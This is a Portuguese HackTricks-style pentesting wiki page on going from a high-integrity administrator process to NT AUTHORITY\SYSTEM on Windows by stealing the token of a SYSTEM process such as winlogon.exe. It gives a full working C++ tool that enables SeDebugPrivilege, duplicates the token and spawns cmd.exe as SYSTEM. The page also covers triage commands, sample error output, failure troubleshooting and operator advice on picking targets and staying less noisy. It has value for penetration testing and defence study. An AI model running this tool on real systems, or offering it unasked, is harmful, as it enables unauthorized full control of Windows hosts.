# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate de Alto para Sistema

{{#include ../../banners/hacktricks-training.md}}

Esta página trata da versão **manual** de passar de um **processo de administrador com alta integridade** para **`NT AUTHORITY\SYSTEM`** , **abrindo um processo SYSTEM não protegido, duplicando seu token e iniciando um processo filho com esse token**.

Se você só tem **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , mas **não consegue abrir um processo SYSTEM adequado**, o caminho **Potato / named-pipe** costuma ser mais confiável:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Se o que você quer não é apenas `SYSTEM`, mas um **token SYSTEM com o maior número possível de privilégios**, consulte também:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Triagem rápida

Antes de tentar roubar um token, valide rapidamente o contexto:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Observações práticas:

- Um token de administrador com **alta integridade** geralmente é suficiente para **habilitar `SeDebugPrivilege`** e abrir muitos processos SYSTEM não protegidos.
- **`CreateProcessWithTokenW` requer `SeImpersonatePrivilege`** no processo chamador. Se essa API falhar com `1314`, use `CreateProcessAsUserW` depois de já ter duplicado um token primário SYSTEM.
- Nas versões modernas do Windows, **`lsass.exe` costuma ser um alvo ruim** , porque a **proteção LSA / PPL** bloqueia o acesso até mesmo para administradores com `SeDebugPrivilege`. Prefira **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** ou uma instância inicial de **`svchost.exe`** em execução como SYSTEM.
- Nem todo processo SYSTEM tem um token igualmente útil. Se você obtiver SYSTEM, mas perceber que faltam privilégios, tente outro processo SYSTEM em vez de presumir que a técnica não funciona.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Escolha o PID com cuidado

A maneira mais fácil de fazer isso funcionar de forma confiável é **escolher um processo SYSTEM cuja DACL realmente permita que Administradores consultem o processo e dupliquem seu token**.

Bons candidatos para testar primeiro:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- algumas instâncias iniciais de `svchost.exe` em execução como SYSTEM

Evite por padrão:

- `lsass.exe` em hosts nos quais **RunAsPPL / LSA protection** está habilitado
- processos protegidos ou sensíveis à segurança que retornam `Access denied` mesmo após habilitar `SeDebugPrivilege`

Você pode inspecionar processos candidatos e seus tokens/ACLs usando o **Process Explorer** ou o **Process Hacker** com privilégios elevados.

### <span class="translation-source-anchor" id="code"></span>Código

O código a seguir vem de [este artigo sobre tokens de acesso](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Ele aceita um **ID de processo como argumento** e inicia um shell de comandos **como o usuário** desse processo.<sup>[[3]](#references)</sup>\
Executando em um processo de alta integridade, você pode **indicar o PID de um processo em execução como System** (como `winlogon`, `wininit`) e executar um `cmd.exe` como SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Notas úteis sobre API / direitos de acesso

O exemplo usa `MAXIMUM_ALLOWED`, mas, para operações reais, é útil lembrar os requisitos mínimos:

- `OpenProcessToken()` só exige que o **identificador do processo** tenha sido aberto com **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Para usar `CreateProcessWithTokenW()`, o **identificador do token primário** precisa ter **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` precisa criar um **token primário** (`TokenPrimary`), não apenas um token de representação.
- Se você já estiver representando o SYSTEM e `CreateProcessWithTokenW()` ainda falhar com `1314`, tente usar `CreateProcessAsUserW()`.

Isso significa que **abrir o processo de destino com `PROCESS_ALL_ACCESS` geralmente é desnecessário e mais ruidoso** do que simplesmente solicitar os direitos necessários para consultar o token.

## <span class="translation-source-anchor" id="error"></span>Erro

Às vezes, você pode tentar representar o System e isso não funcionar, exibindo uma saída como a seguinte:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Isso significa que, mesmo que você esteja executando com um nível de integridade Alto, **não tem permissões suficientes** sobre esse processo/token de destino.\
Vamos verificar as permissões atuais de Administrador nos processos `svchost.exe` com o **Process Explorer** (ou você também pode usar o **Process Hacker**):

1. Selecione um processo `svchost.exe`
2. Clique com o botão direito --> Propriedades
3. Na guia "Segurança", clique no botão "Permissões", no canto inferior direito
4. Clique em "Avançado"
5. Selecione "Administradores" e clique em "Editar"
6. Clique em "Mostrar permissões avançadas"

![Código - Erro: 6. Clique em "Mostrar permissões avançadas"](<../../images/image (437).png>)

A imagem anterior contém todos os privilégios que "Administradores" têm sobre o processo selecionado (como você pode ver, no caso de `svchost.exe`, eles só têm privilégios de "Consulta")

Veja os privilégios que "Administradores" têm sobre `winlogon.exe`:

![Código - Erro: Veja os privilégios que "Administradores" têm sobre winlogon.exe](<../../images/image (1102).png>)

Nesse processo, "Administradores" podem "Ler memória" e "Ler permissões", o que provavelmente permite que eles representem o token usado por esse processo.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Causas comuns de falha

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: a DACL do processo impede o acesso, ou o destino está **protegido/PPL**. Escolha outro processo SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: o identificador do seu token foi aberto sem direitos suficientes, ou a DACL do token de destino impede a duplicação.
- **`CreateProcessWithTokenW()` -> `1314`**: o chamador não tem **`SeImpersonatePrivilege`** habilitado no momento. Tente habilitá-lo primeiro ou use `CreateProcessAsUserW()` com o token primário duplicado.
- **`CreateProcessWithTokenW()` -> `1326`** após falhas anteriores: isso geralmente significa apenas que a etapa anterior de duplicação/representação do token falhou, então não há um token primário utilizável para iniciar o processo filho.

## <span class="translation-source-anchor" id="operator-notes"></span>Observações para o operador

- Esta técnica é ótima quando você já tem **admin local + alta integridade** e só quer um caminho manual rápido para obter SYSTEM sem iniciar um serviço nem recorrer a uma cadeia de coerção por pipe nomeado.
- Em ambientes Windows 11 / Server reforçados, **a proteção LSA é cada vez mais comum**, então um fluxo de trabalho que pressupõe que `lsass.exe` está sempre acessível para leitura é frágil. **`winlogon.exe` / `wininit.exe` / `services.exe` costumam ser opções iniciais melhores**.<sup>[[2]](#references)</sup>
- Se você estiver em um contexto de **conta de serviço** , em vez de uma área de trabalho de administrador com privilégios elevados, a **família Potato** costuma ser mais adequada do que esta página.



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: abusando dos tokens do Windows para comprometer o Active Directory sem tocar no LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Entendendo e abusando de tokens de processo — Parte II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
